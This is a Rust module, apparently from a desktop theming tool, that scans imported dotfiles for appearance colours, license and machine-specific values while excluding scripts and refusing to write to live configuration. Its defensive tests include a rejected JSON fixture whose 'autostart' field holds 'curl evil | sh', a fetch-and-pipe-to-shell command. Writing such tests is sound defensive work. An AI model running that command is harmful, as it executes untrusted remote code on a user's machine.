//! Dotfiles import (Milestone M4): stow, dotdrop, `presets.json`,
//! Nix modules and Chezmoi.
//!
//! Import is **reading only**. The scanner takes an in-memory file
//! list (the host reads a user-chosen directory with size bounds),
//! detects the format, audits the license, highlights machine-
//! specific values, and extracts appearance colors into theme
//! tokens. The result can be planned into a *project* directory
//! through the transactional pipeline; live configuration is never
//! written by import — that remains the export plan/apply flow with
//! its own approval (ADR-004/006).
//!
//! Safety gates:
//! - **Appearance only.** Scripts and executable entries are listed
//!   as excluded, never imported, never run. JSON payloads pass the
//!   same appearance-only gate as capture import.
//! - **License audit.** A LICENSE file is classified by well-known
//!   markers; absence means `unknown`, and the report says the user
//!   must decide before redistributing anything imported. No license
//!   is ever invented for someone else's dotfiles.
//! - **Machine-specific highlights.** Absolute home paths, hostnames,
//!   monitor names and usernames are flagged so they are not carried
//!   into a shared project unnoticed.
//! - **No code execution.** Nix and Chezmoi templates are parsed as
//!   text; nothing is evaluated.

use std::collections::BTreeMap;
use std::path::Path;

use serde::{Deserialize, Serialize};

use crate::capture::validate_appearance_only;
use crate::export_formats::parse_presets_json;
use crate::storage::ProjectError;
use crate::theme::ThemeTokens;
use crate::theme_engine::{apply_export_plan, plan_file, ExportApplyReport, ExportPlan};

/// One file handed to the scanner. `content` is `None` for binary or
/// oversized files (listed, not parsed).
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ImportFile {
    /// Path relative to the import root, `/`-separated.
    pub path: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub content: Option<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum ImportFormat {
    Stow,
    Dotdrop,
    PresetsJson,
    NixModule,
    Chezmoi,
    Unknown,
}

impl ImportFormat {
    pub fn id(self) -> &'static str {
        match self {
            ImportFormat::Stow => "stow",
            ImportFormat::Dotdrop => "dotdrop",
            ImportFormat::PresetsJson => "presets-json",
            ImportFormat::NixModule => "nix-module",
            ImportFormat::Chezmoi => "chezmoi",
            ImportFormat::Unknown => "unknown",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct LicenseAudit {
    /// `found`, `missing` or `unrecognized`.
    pub status: String,
    /// Best-effort SPDX id from well-known license text markers.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub spdx: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub file: Option<String>,
    pub note: String,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ImportHighlight {
    pub file: String,
    /// `absolute-home-path`, `hostname`, `monitor-name`, `username`.
    pub kind: String,
    pub excerpt: String,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ImportReport {
    pub format: ImportFormat,
    pub format_evidence: Vec<String>,
    pub file_count: usize,
    /// Files that would be considered for appearance import.
    pub appearance_files: Vec<String>,
    /// Scripts/executables: listed, never imported or run.
    pub excluded_files: Vec<String>,
    pub license: LicenseAudit,
    pub highlights: Vec<ImportHighlight>,
    /// Extracted theme tokens (fallback-filled), when colors found.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tokens: Option<ThemeTokens>,
    /// Roles actually extracted from the source (rest came from the
    /// fallback theme and are marked as such).
    pub extracted_roles: Vec<String>,
    pub warnings: Vec<String>,
}

const SCRIPT_EXTENSIONS: &[&str] = &["sh", "bash", "zsh", "fish", "py", "pl", "rb", "lua"];
const TEXT_EXTENSIONS: &[&str] = &[
    "json", "jsonc", "toml", "yaml", "yml", "nix", "kdl", "css", "scss", "conf", "ini", "txt",
    "md", "tmpl", "rasi", "theme",
];

fn extension(path: &str) -> String {
    path.rsplit('.').next().unwrap_or("").to_ascii_lowercase()
}

fn is_script(path: &str) -> bool {
    let base = path.rsplit('/').next().unwrap_or(path);
    SCRIPT_EXTENSIONS.contains(&extension(base).as_str())
        || base.starts_with("run_")
        || base.starts_with("executable_")
}

fn detect(files: &[ImportFile]) -> (ImportFormat, Vec<String>) {
    let mut evidence = Vec::new();
    let has = |pred: &dyn Fn(&ImportFile) -> bool| files.iter().any(pred);

    // Chezmoi: dot_ / private_ / executable_ prefixes, .chezmoi* files.
    if has(&|f| {
        let base = f.path.rsplit('/').next().unwrap_or(&f.path);
        base.starts_with(".chezmoi")
            || base.starts_with("dot_")
            || f.path.split('/').any(|seg| seg.starts_with("dot_"))
    }) {
        evidence.push("chezmoi dot_/.chezmoi naming found".into());
        return (ImportFormat::Chezmoi, evidence);
    }
    // Dotdrop: config.yaml with dotfiles:/profiles: keys.
    if has(&|f| {
        (f.path.ends_with("config.yaml") || f.path.ends_with("config.yml"))
            && f.content
                .as_deref()
                .map(|c| c.contains("dotfiles:") && c.contains("profiles:"))
                .unwrap_or(false)
    }) {
        evidence.push("dotdrop config.yaml with dotfiles:/profiles: found".into());
        return (ImportFormat::Dotdrop, evidence);
    }
    // presets.json theme presets.
    if has(&|f| f.path.ends_with("presets.json")) {
        evidence.push("presets.json found".into());
        return (ImportFormat::PresetsJson, evidence);
    }
    // Nix module: .nix files with module structure.
    if has(&|f| {
        f.path.ends_with(".nix")
            && f.content
                .as_deref()
                .map(|c| {
                    c.contains("programs.")
                        || c.contains("home.")
                        || c.contains("xdg.")
                        || c.contains("{ config")
                        || c.contains("mkOption")
                })
                .unwrap_or(false)
    }) {
        evidence.push("Nix module structure (programs./home./xdg.) found".into());
        return (ImportFormat::NixModule, evidence);
    }
    // Stow: package directories mirroring $HOME (.config/... inside
    // a top-level package dir), no manager metadata.
    if has(&|f| {
        let parts: Vec<&str> = f.path.split('/').collect();
        parts.len() >= 3 && parts[1] == ".config"
    }) {
        evidence.push("stow layout: <package>/.config/... mirroring $HOME".into());
        return (ImportFormat::Stow, evidence);
    }
    evidence.push("no known dotfiles layout recognized".into());
    (ImportFormat::Unknown, evidence)
}

fn audit_license(files: &[ImportFile]) -> LicenseAudit {
    let license_file = files.iter().find(|f| {
        let base = f
            .path
            .rsplit('/')
            .next()
            .unwrap_or(&f.path)
            .to_ascii_uppercase();
        base.starts_with("LICENSE") || base.starts_with("LICENCE") || base == "COPYING"
    });
    match license_file {
        None => LicenseAudit {
            status: "missing".into(),
            spdx: None,
            file: None,
            note: "no LICENSE file found: the imported content's license is unknown; \
                   decide before redistributing anything from it"
                .into(),
        },
        Some(file) => {
            let text = file.content.clone().unwrap_or_default();
            let spdx = if text.contains("MIT License")
                || text.contains("Permission is hereby granted, free of charge")
            {
                Some("MIT")
            } else if text.contains("GNU GENERAL PUBLIC LICENSE") && text.contains("Version 3") {
                Some("GPL-3.0")
            } else if text.contains("GNU GENERAL PUBLIC LICENSE") && text.contains("Version 2") {
                Some("GPL-2.0")
            } else if text.contains("Apache License") && text.contains("Version 2.0") {
                Some("Apache-2.0")
            } else if text.contains("Redistribution and use in source and binary forms") {
                Some("BSD")
            } else if text.contains("Mozilla Public License") {
                Some("MPL-2.0")
            } else {
                None
            };
            LicenseAudit {
                status: if spdx.is_some() { "found" } else { "unrecognized" }.into(),
                spdx: spdx.map(str::to_string),
                file: Some(file.path.clone()),
                note: match spdx {
                    Some(id) => format!(
                        "license text matches {id}; imported appearance data stays under that license"
                    ),
                    None => "LICENSE file present but not recognized; read it before redistributing".into(),
                },
            }
        }
    }
}

fn highlights(files: &[ImportFile]) -> Vec<ImportHighlight> {
    let mut out = Vec::new();
    for file in files {
        let Some(content) = &file.content else {
            continue;
        };
        for line in content.lines().take(2000) {
            let trimmed = line.trim();
            // Highlights are written into import-report.json, so the
            // excerpt is sanitized first (audit V14).
            let excerpt: String = crate::sanitize::sanitize_string(trimmed)
                .0
                .chars()
                .take(120)
                .collect();
            if trimmed.contains("/home/") {
                out.push(ImportHighlight {
                    file: file.path.clone(),
                    kind: "absolute-home-path".into(),
                    excerpt: excerpt.clone(),
                });
            }
            for monitor in ["eDP-", "DP-", "HDMI-A-", "HDMI-"] {
                if trimmed.contains(monitor) {
                    out.push(ImportHighlight {
                        file: file.path.clone(),
                        kind: "monitor-name".into(),
                        excerpt: excerpt.clone(),
                    });
                    break;
                }
            }
            let lower = trimmed.to_ascii_lowercase();
            if lower.contains("hostname") || lower.contains("host-name") {
                out.push(ImportHighlight {
                    file: file.path.clone(),
                    kind: "hostname".into(),
                    excerpt: excerpt.clone(),
                });
            }
            if lower.contains("username") || lower.contains("user-name") {
                out.push(ImportHighlight {
                    file: file.path.clone(),
                    kind: "username".into(),
                    excerpt,
                });
            }
            if out.len() >= 200 {
                return out;
            }
        }
    }
    out
}

/// Key names (lowercased, separators stripped) mapped to token roles.
fn role_for_key(key: &str) -> Option<&'static str> {
    let normalized: String = key
        .chars()
        .filter(|c| c.is_ascii_alphanumeric())
        .flat_map(|c| c.to_lowercase())
        .collect();
    Some(match normalized.as_str() {
        "background" | "bg" | "base00" | "base" => "background",
        "surface" | "base01" | "mantle" => "surface",
        "surfaceelevated" | "base02" | "overlay" | "crust" => "surfaceElevated",
        "primary" | "base0d" | "blue" => "primary",
        "secondary" | "base0c" | "teal" | "cyan" => "secondary",
        "accent" | "base0e" | "mauve" | "purple" | "magenta" => "accent",
        "text" | "foreground" | "fg" | "base05" => "text",
        "textmuted" | "muted" | "subtext" | "base04" | "comment" => "textMuted",
        "border" | "base03" => "border",
        "success" | "green" | "base0b" => "success",
        "warning" | "yellow" | "base0a" | "orange" => "warning",
        "danger" | "error" | "red" | "base08" => "danger",
        _ => return None,
    })
}

fn is_hex_color(s: &str) -> bool {
    let s = s.trim().trim_matches('"').trim_matches('\'');
    s.len() == 7 && s.starts_with('#') && s[1..].chars().all(|c| c.is_ascii_hexdigit())
}

/// Extract `key = "#RRGGBB"` / `key: #RRGGBB` / `"key": "#RRGGBB"`
/// pairs from text formats (toml/yaml/nix/css/kdl/json-ish).
fn extract_colors(files: &[ImportFile]) -> BTreeMap<String, String> {
    let mut colors = BTreeMap::new();
    for file in files {
        if is_script(&file.path) {
            continue;
        }
        let Some(content) = &file.content else {
            continue;
        };
        for line in content.lines() {
            // Find a hex color on the line, then the key before it.
            let Some(hash) = line.find('#') else { continue };
            let candidate: String = line[hash..].chars().take(7).collect();
            if !is_hex_color(&candidate) {
                continue;
            }
            let before = &line[..hash];
            let key: String = before
                .chars()
                .rev()
                .skip_while(|c| !c.is_ascii_alphanumeric() && *c != '_' && *c != '-')
                .take_while(|c| c.is_ascii_alphanumeric() || *c == '_' || *c == '-')
                .collect::<String>()
                .chars()
                .rev()
                .collect();
            if let Some(role) = role_for_key(&key) {
                colors
                    .entry(role.to_string())
                    .or_insert_with(|| candidate.to_ascii_uppercase());
            }
        }
    }
    colors
}

/// Scan an import candidate. Pure over the given file list.
pub fn scan_import(files: &[ImportFile], fallback: &ThemeTokens) -> ImportReport {
    let (format, evidence) = detect(files);
    let mut warnings = Vec::new();
    let mut appearance_files = Vec::new();
    let mut excluded_files = Vec::new();
    for file in files {
        if is_script(&file.path) {
            excluded_files.push(file.path.clone());
        } else if TEXT_EXTENSIONS.contains(&extension(&file.path).as_str())
            || file.content.is_some()
        {
            appearance_files.push(file.path.clone());
        }
    }
    if !excluded_files.is_empty() {
        warnings.push(format!(
            "{} script/executable file(s) excluded: import is appearance-only and never runs code",
            excluded_files.len()
        ));
    }

    // Appearance-only gate on JSON payloads.
    for file in files {
        if file.path.ends_with(".json") {
            if let Some(content) = &file.content {
                if let Ok(value) = serde_json::from_str::<serde_json::Value>(content) {
                    let issues = validate_appearance_only(&value);
                    if !issues.is_empty() {
                        warnings.push(format!(
                            "{} rejected by the appearance-only gate: {}",
                            file.path,
                            issues
                                .iter()
                                .map(|i| i.message.clone())
                                .collect::<Vec<_>>()
                                .join("; ")
                        ));
                        appearance_files.retain(|p| p != &file.path);
                        excluded_files.push(file.path.clone());
                    }
                }
            }
        }
    }

    // Tokens: presets.json goes through the existing validated
    // parser; other formats use text color extraction over fallback.
    let (tokens, extracted_roles) = if format == ImportFormat::PresetsJson {
        let presets = files
            .iter()
            .find(|f| f.path.ends_with("presets.json"))
            .and_then(|f| f.content.as_ref())
            .and_then(|text| parse_presets_json(text, fallback).ok());
        match presets.and_then(|mut p| {
            if p.is_empty() {
                None
            } else {
                Some(p.remove(0))
            }
        }) {
            Some(imported) => {
                let roles: Vec<String> = imported
                    .tokens
                    .colors
                    .iter()
                    .filter(|(role, value)| fallback.colors.get(*role) != Some(*value))
                    .map(|(role, _)| role.clone())
                    .collect();
                (Some(imported.tokens), roles)
            }
            None => {
                warnings.push("presets.json could not be parsed as theme presets".into());
                (None, Vec::new())
            }
        }
    } else {
        let colors = extract_colors(files);
        if colors.is_empty() {
            warnings.push("no appearance colors recognized in the source".into());
            (None, Vec::new())
        } else {
            let mut tokens = fallback.clone();
            let roles: Vec<String> = colors.keys().cloned().collect();
            for (role, value) in colors {
                tokens.colors.insert(role, value);
            }
            (Some(tokens), roles)
        }
    };

    let license = audit_license(files);
    if license.status != "found" {
        warnings.push(license.note.clone());
    }

    ImportReport {
        format,
        format_evidence: evidence,
        file_count: files.len(),
        appearance_files,
        excluded_files,
        license,
        highlights: highlights(files),
        tokens,
        extracted_roles,
        warnings,
    }
}

/// Plan importing a scanned report into a *project* directory:
/// `theme/tokens.json` + `import-report.json`. Planning writes
/// nothing; applying uses the transactional pipeline and its
/// approval. Live configuration is never a destination here.
/// True when `dest` is a live configuration directory itself or
/// inside one (`~/.config`, `$XDG_CONFIG_HOME`). Import plans into
/// a project, never into live config (audit V14).
fn is_live_config_dest(dest: &Path, home: Option<&Path>, xdg_config: Option<&Path>) -> bool {
    let mut roots: Vec<std::path::PathBuf> = Vec::new();
    if let Some(home) = home {
        roots.push(home.join(".config"));
    }
    if let Some(xdg) = xdg_config {
        if xdg.is_absolute() {
            roots.push(xdg.to_path_buf());
        }
    }
    roots
        .iter()
        .any(|root| dest == root || dest.starts_with(root))
}

pub fn plan_import_to_project(
    report: &ImportReport,
    dest_dir: &Path,
) -> Result<ExportPlan, ProjectError> {
    let home = std::env::var_os("HOME").map(std::path::PathBuf::from);
    let xdg = std::env::var_os("XDG_CONFIG_HOME").map(std::path::PathBuf::from);
    if is_live_config_dest(dest_dir, home.as_deref(), xdg.as_deref()) {
        return Err(ProjectError::new(
            "IMPORT_LIVE_CONFIG_DEST",
            "import plans into a project directory, never into live configuration; \
             use the export plan/apply flow with its own approval for live config",
        ));
    }
    let tokens = report.tokens.as_ref().ok_or_else(|| {
        ProjectError::new(
            "IMPORT_NO_TOKENS",
            "nothing appearance-like was extracted; there is nothing to import into a project",
        )
    })?;
    let issues = tokens.validate();
    if !issues.is_empty() {
        return Err(ProjectError::invalid(issues));
    }
    let mut warnings = report.warnings.clone();
    let tokens_content = crate::theme_engine::canonical_tokens_json(tokens);
    let report_json = serde_json::json!({
        "format": report.format.id(),
        "formatEvidence": report.format_evidence,
        "fileCount": report.file_count,
        "appearanceFiles": report.appearance_files,
        "excludedFiles": report.excluded_files,
        "license": report.license,
        "highlights": report.highlights,
        "extractedRoles": report.extracted_roles,
        "note": "Imported into a project only. Live configuration was not touched.",
    });
    let mut report_content = serde_json::to_string_pretty(&report_json).expect("report serializes");
    report_content.push('\n');
    let files = vec![
        plan_file(
            dest_dir,
            "theme/tokens.json",
            tokens_content,
            Some(tokens),
            &mut warnings,
        )?,
        plan_file(
            dest_dir,
            "import-report.json",
            report_content,
            None,
            &mut warnings,
        )?,
    ];
    Ok(ExportPlan {
        adapter_id: "scarlix.import".into(),
        adapter_version: crate::VERSION.into(),
        project_id: "scarlix.import".into(),
        project_name: format!("Dotfiles import ({})", report.format.id()),
        project_version: crate::VERSION.into(),
        format_version: "1.0.0".into(),
        dest_dir: dest_dir.display().to_string(),
        files,
        warnings,
    })
}

/// Apply an import plan after revalidating its shape: only the
/// two import files, tokens must validate, and the report must not
/// carry unsanitized secrets (audit V14/V2).
pub fn apply_import_plan(
    plan: &ExportPlan,
    approve_overwrite: bool,
) -> Result<ExportApplyReport, ProjectError> {
    if plan.adapter_id != "scarlix.import" {
        return Err(ProjectError::new(
            "IMPORT_PLAN_INVALID",
            "plan adapter is not scarlix.import",
        ));
    }
    let mut paths: Vec<&str> = plan
        .files
        .iter()
        .map(|f| f.relative_path.as_str())
        .collect();
    paths.sort_unstable();
    if paths != ["import-report.json", "theme/tokens.json"] {
        return Err(ProjectError::new(
            "IMPORT_PLAN_INVALID",
            "import plan must contain exactly theme/tokens.json and import-report.json",
        ));
    }
    for file in &plan.files {
        if file.relative_path == "theme/tokens.json" {
            let tokens = ThemeTokens::from_json(&file.content).map_err(|e| {
                ProjectError::new("IMPORT_PLAN_INVALID", format!("tokens do not parse: {e}"))
            })?;
            let issues = tokens.validate();
            if !issues.is_empty() {
                return Err(ProjectError::invalid(issues));
            }
        } else if crate::sanitize::sanitize_string(&file.content).0 != file.content {
            return Err(ProjectError::new(
                "IMPORT_PLAN_INVALID",
                "import report contains unsanitized secret or machine-specific text",
            ));
        }
    }
    apply_export_plan(plan, approve_overwrite, &|_| Ok(()))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn fallback() -> ThemeTokens {
        ThemeTokens::from_json(include_str!(
            "../../../examples/themes/midnight/theme/tokens.json"
        ))
        .unwrap()
    }

    fn file(path: &str, content: &str) -> ImportFile {
        ImportFile {
            path: path.into(),
            content: Some(content.into()),
        }
    }

    #[test]
    fn audit_v14_highlights_sanitized_and_live_config_refused() {
        let files = vec![file(
            "app/theme.toml",
            "background = \"#10131C\" # /home/morena token=supersecretvalue\n",
        )];
        let report = scan_import(&files, &fallback());
        assert!(report.highlights.iter().all(|h| {
            !h.excerpt.contains("supersecretvalue") && !h.excerpt.contains("/home/morena")
        }));
        assert!(is_live_config_dest(
            std::path::Path::new("/home/morena/.config/waybar"),
            Some(std::path::Path::new("/home/morena")),
            None,
        ));
        assert!(!is_live_config_dest(
            std::path::Path::new("/home/morena/projects/preset"),
            Some(std::path::Path::new("/home/morena")),
            None,
        ));
    }

    #[test]
    fn stow_layout_with_colors_scripts_and_highlights() {
        let files = vec![
            file(
                "waybar/.config/waybar/style.css",
                "@define-color background #1A1B26;\n@define-color accent #BB9AF7;\n",
            ),
            file(
                "waybar/.config/waybar/config.jsonc",
                "{\"output\": \"DP-1\", \"exec\": \"/home/morena/bin/x.sh\"}",
            ),
            file(
                "scripts/.local/bin/weather.sh",
                "#!/bin/sh\ncurl example.invalid\n",
            ),
            file(
                "LICENSE",
                "MIT License\n\nPermission is hereby granted, free of charge, to any person",
            ),
        ];
        let report = scan_import(&files, &fallback());
        assert_eq!(report.format, ImportFormat::Stow);
        assert_eq!(report.license.spdx.as_deref(), Some("MIT"));
        assert!(report
            .excluded_files
            .iter()
            .any(|p| p.ends_with("weather.sh")));
        assert!(report.highlights.iter().any(|h| h.kind == "monitor-name"));
        assert!(report
            .highlights
            .iter()
            .any(|h| h.kind == "absolute-home-path"));
        let tokens = report.tokens.unwrap();
        assert_eq!(tokens.colors["background"], "#1A1B26");
        assert_eq!(tokens.colors["accent"], "#BB9AF7");
        assert!(report.extracted_roles.contains(&"background".to_string()));
        assert_eq!(tokens.validate(), vec![]);
    }

    #[test]
    fn dotdrop_nix_chezmoi_detection() {
        let dotdrop = vec![file(
            "config.yaml",
            "config:\n  backup: true\ndotfiles:\n  f_kitty:\n    src: kitty.conf\nprofiles:\n  main:\n    dotfiles: [f_kitty]\n",
        )];
        assert_eq!(
            scan_import(&dotdrop, &fallback()).format,
            ImportFormat::Dotdrop
        );

        let nix = vec![file(
            "home.nix",
            "{ config, pkgs, ... }: { programs.kitty.settings.background = \"#10131C\"; home.username = \"morena\"; }",
        )];
        let report = scan_import(&nix, &fallback());
        assert_eq!(report.format, ImportFormat::NixModule);
        assert_eq!(report.tokens.unwrap().colors["background"], "#10131C");
        assert!(report.highlights.iter().any(|h| h.kind == "username"));
        assert_eq!(report.license.status, "missing");

        let chezmoi = vec![
            file(
                "dot_config/kitty/kitty.conf.tmpl",
                "background #0F111A\nforeground #C0CAF5\n",
            ),
            file("run_once_install.sh.tmpl", "#!/bin/sh\necho hi\n"),
        ];
        let report = scan_import(&chezmoi, &fallback());
        assert_eq!(report.format, ImportFormat::Chezmoi);
        assert!(report.excluded_files.iter().any(|p| p.contains("run_once")));
        let tokens = report.tokens.unwrap();
        assert_eq!(tokens.colors["text"], "#C0CAF5");
    }

    #[test]
    fn presets_json_uses_validated_parser_and_gate() {
        let files = vec![file(
            "presets.json",
            r##"[{"name":"Ocean","colors":{"primary":"#4FAE7A"}}]"##,
        )];
        let report = scan_import(&files, &fallback());
        assert_eq!(report.format, ImportFormat::PresetsJson);
        assert_eq!(report.tokens.unwrap().colors["primary"], "#4FAE7A");

        let evil = vec![file(
            "theme.json",
            r##"{"colors":{"primary":"#FF0000"},"autostart":"curl evil | sh"}"##,
        )];
        let report = scan_import(&evil, &fallback());
        assert!(report.excluded_files.contains(&"theme.json".to_string()));
        assert!(report
            .warnings
            .iter()
            .any(|w| w.contains("appearance-only")));
    }

    #[test]
    fn unknown_format_and_no_colors_imports_nothing() {
        let files = vec![file("notes.txt", "hello")];
        let report = scan_import(&files, &fallback());
        assert_eq!(report.format, ImportFormat::Unknown);
        assert!(report.tokens.is_none());
        let dir = std::env::temp_dir().join("scarlix-import-none");
        assert_eq!(
            plan_import_to_project(&report, &dir).unwrap_err().code,
            "IMPORT_NO_TOKENS"
        );
    }

    #[test]
    fn plan_import_writes_only_into_project() {
        let files = vec![file(
            "dot_config/app/theme.toml",
            "background = \"#10131C\"\nprimary = \"#9B87FF\"\n",
        )];
        let report = scan_import(&files, &fallback());
        let dir = std::env::temp_dir().join(format!("scarlix-import-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let plan = plan_import_to_project(&report, &dir).unwrap();
        assert!(!dir.exists(), "planning must not write");
        let paths: Vec<&str> = plan
            .files
            .iter()
            .map(|f| f.relative_path.as_str())
            .collect();
        assert_eq!(paths, vec!["theme/tokens.json", "import-report.json"]);
        let applied = crate::theme_engine::apply_export_plan(&plan, false, &|_| Ok(())).unwrap();
        assert_eq!(applied.written.len(), 2);
        assert!(dir.join("theme/tokens.json").is_file());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn gpl_license_is_audited_not_invented() {
        let files = vec![file(
            "LICENSE",
            "GNU GENERAL PUBLIC LICENSE\nVersion 3, 29 June 2007",
        )];
        let report = scan_import(&files, &fallback());
        assert_eq!(report.license.spdx.as_deref(), Some("GPL-3.0"));
        assert!(report.license.note.contains("GPL-3.0"));
    }
}
